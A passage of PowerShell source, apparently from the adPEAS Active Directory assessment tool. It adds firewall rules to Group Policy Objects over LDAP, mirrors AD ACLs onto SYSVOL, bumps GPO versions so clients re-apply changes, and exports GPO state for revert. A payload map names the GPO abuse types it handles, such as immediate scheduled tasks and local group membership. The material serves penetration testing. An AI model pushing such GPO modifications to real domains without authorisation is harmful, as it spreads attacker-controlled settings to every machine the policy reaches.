                        # Update GPO machine extensions in AD (GPP Firewall CSE)
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCMachineExtensionNames) { $gpoResult.gPCMachineExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch '6A4C88C6-C502-4f74-8F60-2CB23EDC24E2') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $machineExtensions } else { $machineExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCMachineExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCMachineExtensionNames with GPP Firewall extension"
                        }

                        # Increment GPO version
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementMachine -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "AddFirewallRule"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                RuleName = $RuleName
                                Direction = $RuleDirection
                                Action = $RuleAction
                                Protocol = $RuleProtocol
                                LocalPort = $RuleLocalPort
                                RemotePort = $RuleRemotePort
                                RemoteAddress = $RuleRemoteAddress
                                Program = $RuleProgram
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "Firewall rule added successfully"
                            }
                        } else {
                            Show-Line "Successfully added Firewall Rule to GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Rule Name:" $RuleName
                            Show-KeyValue "Direction:" $RuleDirection
                            Show-KeyValue "Action:" $RuleAction
                            Show-KeyValue "Protocol:" $RuleProtocol
                            if ($RuleLocalPort) { Show-KeyValue "Local Port:" $RuleLocalPort }
                            if ($RuleRemotePort) { Show-KeyValue "Remote Port:" $RuleRemotePort }
                            if ($RuleRemoteAddress -ne 'Any') { Show-KeyValue "Remote Address:" $RuleRemoteAddress }
                            if ($RuleProgram) { Show-KeyValue "Program:" $RuleProgram }
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to add Firewall Rule: $_"
                    }
                }
            }

            # Auto-sync SYSVOL for SetOwner and GrantRights (unless -NoSYSVOL is specified)
            if ($PSCmdlet.ParameterSetName -in @('SetOwner', 'GrantRights') -and -not $NoSYSVOL) {
                Write-Log "[Set-DomainGPO] Auto-syncing SYSVOL permissions after $($PSCmdlet.ParameterSetName)..."

                $syncResult = Sync-GPOSYSVOLPermissions -GPODN $GPODN -GPOName $GPOName -Credential $Credential

                # Update result object with SYSVOL sync status
                if ($PSCmdlet.ParameterSetName -eq 'SetOwner' -and $Script:_SetOwnerResult) {
                    $Script:_SetOwnerResult.SYSVOLSynced = $syncResult.Success
                    if (-not $syncResult.Success) {
                        $Script:_SetOwnerResult.Message = "Owner changed but SYSVOL sync failed: $($syncResult.Message)"
                    }
                } elseif ($PSCmdlet.ParameterSetName -eq 'GrantRights' -and $Script:_GrantRightsResult) {
                    $Script:_GrantRightsResult.SYSVOLSynced = $syncResult.Success
                    if (-not $syncResult.Success) {
                        $Script:_GrantRightsResult.Message = "Rights granted but SYSVOL sync failed: $($syncResult.Message)"
                    }
                }

                if ($syncResult.Success) {
                    if (-not $PassThru) {
                        Show-Line "SYSVOL permissions synchronized automatically" -Class Hint
                    }
                } else {
                    if (-not $PassThru) {
                        Write-adPEASWarning "[Set-DomainGPO] SYSVOL auto-sync failed: $($syncResult.Message)"
                        Write-adPEASWarning "    Use -NoSYSVOL to skip SYSVOL sync, or fix manually with: Set-DomainGPO -Identity '$GPOName' -SyncSYSVOL"
                    }
                }
            } elseif ($PSCmdlet.ParameterSetName -in @('SetOwner', 'GrantRights') -and $NoSYSVOL) {
                # NoSYSVOL flag set - mark as skipped
                if ($PSCmdlet.ParameterSetName -eq 'SetOwner' -and $Script:_SetOwnerResult) {
                    $Script:_SetOwnerResult.SYSVOLSynced = $false
                    $Script:_SetOwnerResult.Message = "Owner changed (SYSVOL sync skipped via -NoSYSVOL)"
                } elseif ($PSCmdlet.ParameterSetName -eq 'GrantRights' -and $Script:_GrantRightsResult) {
                    $Script:_GrantRightsResult.SYSVOLSynced = $false
                    $Script:_GrantRightsResult.Message = "Rights granted (SYSVOL sync skipped via -NoSYSVOL)"
                }
            }

            # Return PassThru result for SetOwner/GrantRights (after SYSVOL sync)
            if ($PassThru -and $PSCmdlet.ParameterSetName -eq 'SetOwner' -and $Script:_SetOwnerResult) {
                $resultToReturn = $Script:_SetOwnerResult
                $Script:_SetOwnerResult = $null  # Clean up Script-scope variable
                return $resultToReturn
            } elseif ($PassThru -and $PSCmdlet.ParameterSetName -eq 'GrantRights' -and $Script:_GrantRightsResult) {
                $resultToReturn = $Script:_GrantRightsResult
                $Script:_GrantRightsResult = $null  # Clean up Script-scope variable
                return $resultToReturn
            }

        } catch {
            # Decode the LDAP write failure into an actionable message (LDAP ResultCode
            # + AD server sub-error) instead of the generic ".NET" exception text.
            $writeError = Resolve-LDAPWriteError -Exception $_.Exception -Operation "modify GPO '$Identity'"
            Write-Log ("[Set-DomainGPO] Error: " + $writeError.Formatted)

            if ($PassThru) {
                return [PSCustomObject]@{
                    Operation  = $PSCmdlet.ParameterSetName
                    GPO        = $Identity
                    Success    = $false
                    ResultCode = $writeError.ResultCode
                    ResultName = $writeError.ResultName
                    Message    = $writeError.Formatted
                }
            } else {
                Write-Error ("[Set-DomainGPO] Failed to modify GPO '$Identity'." + [Environment]::NewLine + '  ' + $writeError.Formatted)
            }
        }
    }

    end {
        # Clean up Script-scope variables (in case not already cleaned by PassThru return)
        $Script:_SetOwnerResult = $null
        $Script:_GrantRightsResult = $null
        Write-Log "[Set-DomainGPO] GPO modification completed"
    }
}

# Internal helper: resolves where a GPO's content is written.
#
# A client reads gpt.ini and the policy content from the folder gPCFileSysPath names, not
# from the folder the GUID of the policy names in SYSVOL (MS-GPOL; measured, see
# Get-GPOContentPathKind). A change written to the GUID folder of a redirected GPO reaches
# no client. This resolves, once per call, the folder to write to and the share to reach it
# over, so every content path and the version bump land where the clients read.
function Resolve-GPOWriteLocation {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $false)]
        [AllowEmptyString()]
        [string]$ContentPath,

        [Parameter(Mandatory = $true)]
        [string]$GUID,

        [Parameter(Mandatory = $true)]
        [string]$DomainName
    )

    $trimmed = ([string]$ContentPath).Trim().TrimEnd([char]0x5C)
    $defaultTail = "$DomainName\Policies\$GUID"
    $defaultRoot = "\\$DomainName\SYSVOL\$DomainName\Policies\$GUID"

    $kind = Get-GPOContentPathKind -Path $trimmed -GUID $GUID
    if ($kind.Kind -eq 'SYSVOL') {
        # The GPO's own folder. A null UNCRoot leaves the SYSVOL share to Invoke-SMBAccess's
        # auto-detect, which carries the tested Kerberos/SimpleBind host handling; the tail
        # is the GUID folder under that share, exactly as before this resolver existed.
        $clientRoot = if ($trimmed) { $trimmed } else { $defaultRoot }
        return [PSCustomObject]@{
            Redirected = $false; Writable = $true
            UNCRoot = $null; RelativeTail = $defaultTail; ClientRoot = $clientRoot; Location = $null
        }
    }

    # Redirected. Write to the folder the attribute names, over the share it names.
    if ($trimmed -match '^\\\\([^\\]+)\\([^\\]+)(?:\\(.*))?$') {
        return [PSCustomObject]@{
            Redirected = $true; Writable = $true
            UNCRoot = "\\$($Matches[1])\$($Matches[2])"; RelativeTail = [string]$Matches[3]
            ClientRoot = $trimmed; Location = $kind.Location
        }
    }

    # Redirected to something that is not a network path (e.g. a local path): there is no
    # share to write over, and writing to the unused GUID folder would be a silent no-op.
    return [PSCustomObject]@{
        Redirected = $true; Writable = $false
        UNCRoot = $null; RelativeTail = $null; ClientRoot = $trimmed; Location = $kind.Location
    }
}

# Internal helper: before a content write, names the redirected folder it goes to, and
# refuses a redirect target that cannot be reached over SMB.
function Assert-GPOWriteLocation {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]
        [PSCustomObject]$WriteLocation,

        [Parameter(Mandatory = $false)]
        [switch]$Quiet
    )

    if (-not $WriteLocation.Redirected) { return }
    if (-not $WriteLocation.Writable) {
        throw "This GPO's clients read its content from '$($WriteLocation.ClientRoot)', not a network path adPEAS can write to - nothing was changed"
    }
    if (-not $Quiet) {
        Show-Line "This GPO's clients read it from a folder other than its own in SYSVOL - acting on that folder" -Class Hint
        Show-KeyValue "Redirected folder:" $WriteLocation.ClientRoot
    }
}

# Internal helper: loads a policy XML file that is about to be changed and saved back.
# Decoded as the checks decode it (ConvertFrom-SYSVOLFileBytes): Get-Content on Windows
# PowerShell 5.1 reads a file without a byte order mark as ANSI - adPEAS on PowerShell 7
# creates one that way - and the save writes UTF-8, which double-encodes every non-ASCII
# character already in the file (measured). The bytes come from the file itself, not from
# Read-GPOContentBytes: that can return a scan's copy of a redirected policy's file, and the
# save would write that copy back over the live one.
function Read-GPOXmlForUpdate {
    [CmdletBinding()]
    [OutputType([xml])]
    param(
        [Parameter(Mandatory = $true)]
        [string]$Path
    )

    return [xml](ConvertFrom-SYSVOLFileBytes -Bytes ([System.IO.File]::ReadAllBytes($Path)))
}

# Internal helper function for SYSVOL permission synchronization
function Sync-GPOSYSVOLPermissions {
    <#
    .SYNOPSIS
        Internal helper to synchronize AD GPO permissions to SYSVOL folder.
    .DESCRIPTION
        Reads AD object ACLs and mirrors them to SYSVOL folder.
        Maps AD rights to NTFS rights for GPMC compatibility.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory=$true)]
        [string]$GPODN,

        [Parameter(Mandatory=$true)]
        [string]$GPOName,

        [Parameter(Mandatory=$false)]
        [System.Management.Automation.PSCredential]$Credential
    )

    try {
        Write-Log "[Sync-GPOSYSVOLPermissions] Starting SYSVOL sync for: $GPOName"

        # Extract GUID from GPO DN
        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
        if (-not $GPOGUID) {
            return [PSCustomObject]@{
                Operation = "SyncSYSVOL"
                GPO = $GPOName
                Success = $false
                Message = "Could not extract GUID from GPO DN: $GPODN"
            }
        }

        # Read AD object ACLs via Invoke-LDAPSearch -Raw
        Write-Log "[Sync-GPOSYSVOLPermissions] Reading AD ACLs from: $GPODN"
        $ADACEs = $null
        $ADOwner = $null

        $SDResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('nTSecurityDescriptor') -SizeLimit 1 -Raw)[0]
        if (-not $SDResult -or -not $SDResult.nTSecurityDescriptor) {
            throw "Could not read security descriptor from GPO: $GPODN"
        }
        $SDBytes = [byte[]]($SDResult.nTSecurityDescriptor)
        $ADSecurityDescriptor = New-Object System.DirectoryServices.ActiveDirectorySecurity
        $ADSecurityDescriptor.SetSecurityDescriptorBinaryForm($SDBytes)

        # Extract ACEs and Owner
        $ADACEs = $ADSecurityDescriptor.GetAccessRules($true, $false, [System.Security.Principal.SecurityIdentifier])
        $ADOwner = $ADSecurityDescriptor.GetOwner([System.Security.Principal.SecurityIdentifier])

        # Map AD rights to NTFS rights
        # Only map non-object-specific ACEs (ObjectType = empty GUID means "applies to entire object")
        # Object-specific ACEs (e.g., WriteProperty on a specific AD attribute) should NOT grant
        # broad NTFS rights on SYSVOL folders.
        #
        # AD Rights constants:
        # - 0xF01FF = GenericAll (Full Control)
        # - 0xF00FF = Full Control minus Delete
        # - 0x20094 = GenericRead (Read + ListChildren + ReadProperty)
        # - 0x20028 = GenericWrite (Self + WriteProperty + CreateChild)
        # - 0x100 = ExtendedRight (used for "Apply Group Policy")
        $emptyGuid = [System.Guid]::Empty
        $SYSVOLACEData = @()
        foreach ($ADACE in $ADACEs) {
            # Skip object-specific ACEs - they grant rights only on specific AD attributes/properties
            # and should not be mapped to NTFS permissions (would grant overly broad SYSVOL access)
            if ($ADACE.ObjectType -ne $emptyGuid) {
                Write-Log "[Sync-GPOSYSVOLPermissions] Skipping object-specific ACE: Trustee=$($ADACE.IdentityReference.Value), ObjectType=$($ADACE.ObjectType)"
                continue
            }

            $TrusteeSID = $ADACE.IdentityReference.Value
            $ADRights = [int]$ADACE.ActiveDirectoryRights
            $AccessType = $ADACE.AccessControlType

            $NTFSRights = [System.Security.AccessControl.FileSystemRights]::None

            # Full Control: ADRights >= 0xF0000 indicates management access
            if ($ADRights -ge 0xF0000) {
                $NTFSRights = [System.Security.AccessControl.FileSystemRights]::FullControl
            }
            # Write/Modify: GenericWrite (0x20028) or WriteProperty with Delete
            elseif (($ADRights -band 0x20028) -eq 0x20028 -or (($ADRights -band 0x20) -eq 0x20 -and ($ADRights -band 0x10000) -ne 0)) {
                $NTFSRights = [System.Security.AccessControl.FileSystemRights]::Modify
            }
            # Read: GenericRead (0x20094) or ExtendedRight (0x100) = Apply GPO = Read on SYSVOL
            else {
                $NTFSRights = [System.Security.AccessControl.FileSystemRights]::ReadAndExecute
            }

            Write-Log "[Sync-GPOSYSVOLPermissions] Mapped: Trustee=$TrusteeSID, ADRights=0x$($ADRights.ToString('X')) -> NTFSRights=$NTFSRights"

            $SYSVOLACEData += @{
                TrusteeSID = $TrusteeSID
                NTFSRights = $NTFSRights
                AccessType = $AccessType
            }
        }

        # Consolidate ACEs: Keep highest privilege per trustee
        $ConsolidatedACEs = @{}
        foreach ($ace in $SYSVOLACEData) {
            $key = "$($ace.TrusteeSID)|$($ace.AccessType)"
            if ($ConsolidatedACEs.ContainsKey($key)) {
                $existing = $ConsolidatedACEs[$key]
                if ([int]$ace.NTFSRights -gt [int]$existing.NTFSRights) {
                    $ConsolidatedACEs[$key] = $ace
                }
            } else {
                $ConsolidatedACEs[$key] = $ace
            }
        }
        $SYSVOLACEData = @($ConsolidatedACEs.Values)
        Write-Log "[Sync-GPOSYSVOLPermissions] Consolidated to $($SYSVOLACEData.Count) unique ACEs"

        # Prepare closure variables
        $domainName = $Script:LDAPContext.Domain
        $gpoGuid = $GPOGUID
        $ownerSID = $ADOwner.Value

        # Captured script block, not a direct call: GetNewClosure() binds the block below
        # to a new module, which resolves a function name only if it is global.
        $logger = { param($m) Write-Log $m }

        # Use Invoke-SMBAccess for authenticated SYSVOL access
        $smbResult = Invoke-SMBAccess -Description "Sync GPO SYSVOL permissions" -ErrorHandling Stop -ScriptBlock {
            param($basePath)

            $gpoBasePath = Join-Path $basePath "$domainName\Policies\$gpoGuid"

            if (-not (Test-Path $gpoBasePath)) {
                throw "SYSVOL folder not found: $gpoBasePath"
            }

            & $logger "[Sync-GPOSYSVOLPermissions] Updating ACLs on: $gpoBasePath"

            # Set owner to match AD object. This needs SeRestorePrivilege (or membership in
            # the target principal) to succeed at the filesystem level, which the account
            # running this rarely has - kept in its own Get-Acl/Set-Acl round trip so a
            # rejected owner can't poison the ACE mirroring below. SetOwner() only mutates
            # the in-memory ActiveDirectorySecurity object and never throws; the real failure
            # only surfaces later, at Set-Acl - if that Set-Acl shared the same $acl object
            # used for the ACE-mirroring Set-Acl below, its failure would discard every
            # mirrored ACE too, not just the owner change.
            try {
                $ownerAcl = Get-Acl -Path $gpoBasePath
                $ownerIdentity = New-Object System.Security.Principal.SecurityIdentifier($ownerSID)
                $ownerAcl.SetOwner($ownerIdentity)
                Set-Acl -Path $gpoBasePath -AclObject $ownerAcl -ErrorAction Stop
                & $logger "[Sync-GPOSYSVOLPermissions] Set owner to: $ownerSID"
            } catch {
                & $logger "[Sync-GPOSYSVOLPermissions] Warning: Could not set owner: $_"
            }

            $acl = Get-Acl -Path $gpoBasePath

            # Disable inheritance and clear existing rules
            $acl.SetAccessRuleProtection($true, $false)
            $acl.Access | ForEach-Object { $acl.RemoveAccessRule($_) | Out-Null }

            # Apply mirrored ACEs
            foreach ($aceData in $SYSVOLACEData) {
                try {
                    $sid = New-Object System.Security.Principal.SecurityIdentifier($aceData.TrusteeSID)
                    $rule = New-Object System.Security.AccessControl.FileSystemAccessRule(
                        $sid,
                        $aceData.NTFSRights,
                        ([System.Security.AccessControl.InheritanceFlags]::ContainerInherit -bor [System.Security.AccessControl.InheritanceFlags]::ObjectInherit),
                        [System.Security.AccessControl.PropagationFlags]::None,
                        $aceData.AccessType
                    )
                    $acl.AddAccessRule($rule)
                    & $logger "[Sync-GPOSYSVOLPermissions] Added ACE: $($aceData.TrusteeSID) = $($aceData.NTFSRights)"
                } catch {
                    & $logger "[Sync-GPOSYSVOLPermissions] Warning: Could not add ACE for $($aceData.TrusteeSID): $_"
                }
            }

            # Apply ACL to GPO root folder (inheritance disabled, explicit ACEs with ContainerInherit|ObjectInherit)
            Set-Acl -Path $gpoBasePath -AclObject $acl -ErrorAction Stop

            # Enable inheritance on subfolders so they inherit from the GPO root
            # The root ACEs have ContainerInherit|ObjectInherit flags, so children inherit automatically
            foreach ($subPath in @((Join-Path $gpoBasePath "Machine"), (Join-Path $gpoBasePath "User"))) {
                if (Test-Path $subPath) {
                    try {
                        $subAcl = Get-Acl -Path $subPath
                        # Enable inheritance ($false = do NOT protect from parent, $false = do NOT preserve existing)
                        $subAcl.SetAccessRuleProtection($false, $false)
                        Set-Acl -Path $subPath -AclObject $subAcl -ErrorAction SilentlyContinue
                        & $logger "[Sync-GPOSYSVOLPermissions] Enabled inheritance on: $subPath"
                    } catch {
                        & $logger "[Sync-GPOSYSVOLPermissions] Warning: Could not enable inheritance on $subPath : $_"
                    }
                }
            }

            return @{
                Success = $true
                SYSVOLPath = $gpoBasePath
                ACECount = $SYSVOLACEData.Count
            }
        }.GetNewClosure()

        if ($smbResult -and $smbResult.Success) {
            return [PSCustomObject]@{
                Operation = "SyncSYSVOL"
                GPO = $GPOName
                GPOGUID = $GPOGUID
                SYSVOLPath = $smbResult.SYSVOLPath
                ACECount = $smbResult.ACECount
                Success = $true
                Message = "SYSVOL permissions synchronized successfully"
            }
        } else {
            return [PSCustomObject]@{
                Operation = "SyncSYSVOL"
                GPO = $GPOName
                Success = $false
                Message = "SYSVOL sync returned no result"
            }
        }

    } catch {
        Write-Log "[Sync-GPOSYSVOLPermissions] Error: $_"
        return [PSCustomObject]@{
            Operation = "SyncSYSVOL"
            GPO = $GPOName
            Success = $false
            Message = $_.Exception.Message
        }
    }
}

# Internal helper function to increment GPO version
function Update-GPOVersion {
    <#
    .SYNOPSIS
        Internal helper to increment GPO version in AD and SYSVOL.
    .DESCRIPTION
        GPO version is stored in two places:
        1. AD object: versionNumber attribute (combined User/Machine version)
        2. SYSVOL: GPT.INI file (Version= line)

        Version format:
        - versionNumber = (UserVersion * 65536) + MachineVersion
        - Machine changes: Increment MachineVersion by 1
        - User changes: Increment UserVersion by 1

        Clients poll for version changes to know when to re-apply GPO.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory=$true)]
        [string]$GPODN,

        [Parameter(Mandatory=$true)]
        [string]$GPOName,

        [Parameter(Mandatory=$false)]
        [System.Management.Automation.PSCredential]$Credential,

        [Parameter(Mandatory=$false)]
        [switch]$IncrementMachine,

        [Parameter(Mandatory=$false)]
        [switch]$IncrementUser,

        [Parameter(Mandatory=$false)]
        [PSCustomObject]$WriteLocation
    )

    try {
        Write-Log "[Update-GPOVersion] Incrementing GPO version for: $GPOName"

        # Default to Machine if neither specified
        if (-not $IncrementMachine -and -not $IncrementUser) {
            $IncrementMachine = $true
        }

        # Extract GUID from GPO DN
        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
        if (-not $GPOGUID) {
            return [PSCustomObject]@{
                Operation = "UpdateGPOVersion"
                GPO = $GPOName
                Success = $false
                Message = "Could not extract GUID from GPO DN: $GPODN"
            }
        }

        # Step 1: Read current version from AD via Invoke-LDAPSearch
        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('versionNumber') -SizeLimit 1)[0]
        $currentVersion = if ($gpoResult -and $gpoResult.versionNumber) { [int]$gpoResult.versionNumber } else { 0 }

        Write-Log "[Update-GPOVersion] Current AD version: $currentVersion"

        # Decode version: High word = User version, Low word = Machine version
        $userVersion = [math]::Floor($currentVersion / 65536)
        $machineVersion = $currentVersion -band 0xFFFF

        Write-Log "[Update-GPOVersion] User version: $userVersion, Machine version: $machineVersion"

        # Increment appropriate version
        if ($IncrementMachine) {
            $machineVersion++
            Write-Log "[Update-GPOVersion] Incremented Machine version to: $machineVersion"
        }
        if ($IncrementUser) {
            $userVersion++
            Write-Log "[Update-GPOVersion] Incremented User version to: $userVersion"
        }

        # Calculate new combined version
        $newVersion = ($userVersion * 65536) + $machineVersion
        Write-Log "[Update-GPOVersion] New combined version: $newVersion"

        # Step 2: Update AD versionNumber via ModifyRequest
        $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
        $ModifyRequest.DistinguishedName = $GPODN
        $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
        $Modification.Name = "versionNumber"
        $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
        $Modification.Add([string]$newVersion) | Out-Null
        $ModifyRequest.Modifications.Add($Modification) | Out-Null
        $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
        if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
            throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
        }
        Write-Log "[Update-GPOVersion] Updated AD versionNumber to: $newVersion"

        # Step 3: Update SYSVOL GPT.INI, in the folder this GPO's clients read it from.
        $domainName = $Script:LDAPContext.Domain
        $gpoGuid = $GPOGUID
        $relTail = if ($WriteLocation -and $WriteLocation.RelativeTail) { $WriteLocation.RelativeTail } else { "$domainName\Policies\$gpoGuid" }
        $uncRoot = if ($WriteLocation) { $WriteLocation.UNCRoot } else { $null }
        $newVersionVal = $newVersion

        # Captured script block, not a direct call: GetNewClosure() binds the block below
        # to a new module, which resolves a function name only if it is global.
        $logger = { param($m) Write-Log $m }

        # Invoke-SMBAccess's -ErrorHandling only accepts Silent/Warn/Stop - 'Continue' is not
        # a member of its ValidateSet and threw a parameter-binding exception on every call,
        # caught by this function's own outer catch below and discarding the AD versionNumber
        # write that had already succeeded a few lines above. 'Warn' is the closest match to
        # the soft-fail behavior this function was written for: $sysvolSuccess is computed
        # from the result afterward rather than this function throwing on a SYSVOL failure.
        $smbResult = Invoke-SMBAccess -UNCPath $uncRoot -Description "Update GPO version in GPT.INI" -ErrorHandling Warn -ScriptBlock {
            param($basePath)

            $gptIniPath = Join-Path $basePath "$relTail\GPT.INI"

            if (-not (Test-Path $gptIniPath)) {
                & $logger "[Update-GPOVersion] GPT.INI not found, creating new one"
                $gptIniContent = "[General]`r`nVersion=$newVersionVal"
            } else {
                $gptIniContent = Get-Content -Path $gptIniPath -Raw

                if ($gptIniContent -match 'Version=\d+') {
                    $gptIniContent = $gptIniContent -replace 'Version=\d+', "Version=$newVersionVal"
                } else {
                    # Add Version line if missing
                    if ($gptIniContent -match '\[General\]') {
                        $gptIniContent = $gptIniContent -replace '(\[General\])', "`$1`r`nVersion=$newVersionVal"
                    } else {
                        $gptIniContent = "[General]`r`nVersion=$newVersionVal`r`n$gptIniContent"
                    }
                }
            }

            Set-Content -Path $gptIniPath -Value $gptIniContent -Force -ErrorAction Stop
            & $logger "[Update-GPOVersion] Updated GPT.INI: $gptIniPath"

            return @{
                Success = $true
                GPTIniPath = $gptIniPath
            }
        }.GetNewClosure()

        $sysvolSuccess = $smbResult -and $smbResult.Success

        return [PSCustomObject]@{
            Operation = "UpdateGPOVersion"
            GPO = $GPOName
            GPOGUID = $GPOGUID
            PreviousVersion = $currentVersion
            NewVersion = $newVersion
            UserVersion = $userVersion
            MachineVersion = $machineVersion
            SYSVOLUpdated = $sysvolSuccess
            Success = $true
            Message = "GPO version updated successfully"
        }

    } catch {
        Write-Log "[Update-GPOVersion] Error: $_"
        return [PSCustomObject]@{
            Operation = "UpdateGPOVersion"
            GPO = $GPOName
            Success = $false
            Message = $_.Exception.Message
        }
    }
}

# ============================================================================
# Backup / Revert helpers (aligned to the Set-CertificateTemplate -Export/-Import idiom)
# ============================================================================

<#
.SYNOPSIS
    Returns the static map of GPO Preference/Script payload types used by the
    surgical Remove-* operations: relative SYSVOL file, XML root/item element,
    Client-Side-Extension (CSE) tool GUID, and the AD extension attribute.
#>
function Get-GPOPayloadMap {
    return @{
        ScheduledTask    = @{ Rel='Machine\Preferences\ScheduledTasks\ScheduledTasks.xml'; Root='ScheduledTasks'; Item='ImmediateTaskV2'; CSE='{CAB54552-DEEA-4691-817E-ED4A4D1AFC72}'; Attr='gPCMachineExtensionNames' }
        LocalGroupMember = @{ Rel='Machine\Preferences\Groups\Groups.xml';                 Root='Groups';         Item='Group';          CSE='{17D89FEC-5C44-4972-B12D-241CAEF74509}'; Attr='gPCMachineExtensionNames' }
        Service          = @{ Rel='Machine\Preferences\Services\Services.xml';             Root='NTServices';     Item='NTService';      CSE='{7150F9BF-48AD-4DA4-A49C-29EF4A8369BA}'; Attr='gPCMachineExtensionNames' }
        DeployedFile     = @{ Rel='Machine\Preferences\Files\Files.xml';                   Root='Files';          Item='File';           CSE='{3BAE7E51-E3F4-41D0-853D-AEB06EFFDBE1}'; Attr='gPCMachineExtensionNames' }
        FirewallRule     = @{ Rel='Machine\Preferences\WindowsFirewall\WindowsFirewall.xml'; Root='FirewallRules'; Item='*';             CSE='{6A4C88C6-C502-4f74-8F60-2CB23EDC24E2}'; Attr='gPCMachineExtensionNames' }
    }
}

<#
.SYNOPSIS
    Removes any [..] block from a gPC*ExtensionNames string that references the
    given CSE tool GUID. Used to clean up the AD extension list when the last
    payload of a type has been removed from SYSVOL.
#>
function Remove-GPOCSEBlock {
    [CmdletBinding()]
    param([string]$Extensions, [string]$CSEGuid)
    if ([string]::IsNullOrEmpty($Extensions)) { return $Extensions }
    $blocks = [regex]::Matches($Extensions, '\[[^\]]*\]') | ForEach-Object { $_.Value }
    $kept = @($blocks | Where-Object { $_ -notmatch [regex]::Escape($CSEGuid) })
    return ($kept -join '')
}

<#
.SYNOPSIS
    Writes a single AD attribute on the GPO via ModifyRequest. A $null/empty
    value deletes the attribute (only attempted when it currently exists).
#>
function Set-GPOAttributeRaw {
    [CmdletBinding()]
    param([string]$GPODN, [string]$Name, $Value, [bool]$CurrentlyPresent = $true)
    $req = New-Object System.DirectoryServices.Protocols.ModifyRequest
    $req.DistinguishedName = $GPODN
    $mod = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
    $mod.Name = $Name
    if ($null -eq $Value -or $Value -eq '') {
        if (-not $CurrentlyPresent) { return $true }  # nothing to delete
        $mod.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Delete
    } else {
        $mod.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
        $mod.Add([string]$Value) | Out-Null
    }
    $req.Modifications.Add($mod) | Out-Null
    $resp = $Script:LdapConnection.SendRequest($req)
    return ($resp.ResultCode -eq [System.DirectoryServices.Protocols.ResultCode]::Success)
}

<#
.SYNOPSIS
    Exports the full restorable state of a GPO to a single JSON file:
    AD attributes (gPC*ExtensionNames, versionNumber, nTSecurityDescriptor as SDDL)
    plus a recursive, base64-encoded snapshot of the GPO's entire SYSVOL tree.
#>
function Export-GPOState {
    [CmdletBinding()]
    param(
        [string]$GPODN, [string]$GPOName, [string]$GPOGUID, [string]$Path,
        [System.Management.Automation.PSCredential]$Credential,
        [PSCustomObject]$WriteLocation
    )

    # --- AD attributes ---
    $g = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames','gPCUserExtensionNames','versionNumber') -SizeLimit 1)[0]

    $sddl = $null
    $rawAcl = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('nTSecurityDescriptor') -Raw -SizeLimit 1)[0]
    if ($rawAcl -and $rawAcl.nTSecurityDescriptor -is [byte[]]) {
        try {
            $rsd = New-Object System.Security.AccessControl.RawSecurityDescriptor($rawAcl.nTSecurityDescriptor, 0)
            $sddl = $rsd.GetSddlForm([System.Security.AccessControl.AccessControlSections]::All)
        } catch { Write-Log "[Export-GPOState] Could not derive SDDL: $($_.Exception.Message)" }
    }

    # --- SYSVOL tree ---
    $domainName = $Script:LDAPContext.Domain
    $guid = $GPOGUID
    $relTail = if ($WriteLocation -and $WriteLocation.RelativeTail) { $WriteLocation.RelativeTail } else { "$domainName\Policies\$guid" }
    $uncRoot = if ($WriteLocation) { $WriteLocation.UNCRoot } else { $null }
    $files = Invoke-SMBAccess -UNCPath $uncRoot -Description "Export GPO SYSVOL tree" -ErrorHandling Stop -ScriptBlock {
        param($basePath)
        $root = Join-Path $basePath $relTail
        if (-not (Test-Path $root)) { return ,@() }
        $sha = [System.Security.Cryptography.SHA256]::Create()
        $out = @()
        Get-ChildItem -Path $root -Recurse -File -ErrorAction Stop | ForEach-Object {
            $rel = $_.FullName.Substring($root.Length).TrimStart('\')
            $bytes = [System.IO.File]::ReadAllBytes($_.FullName)
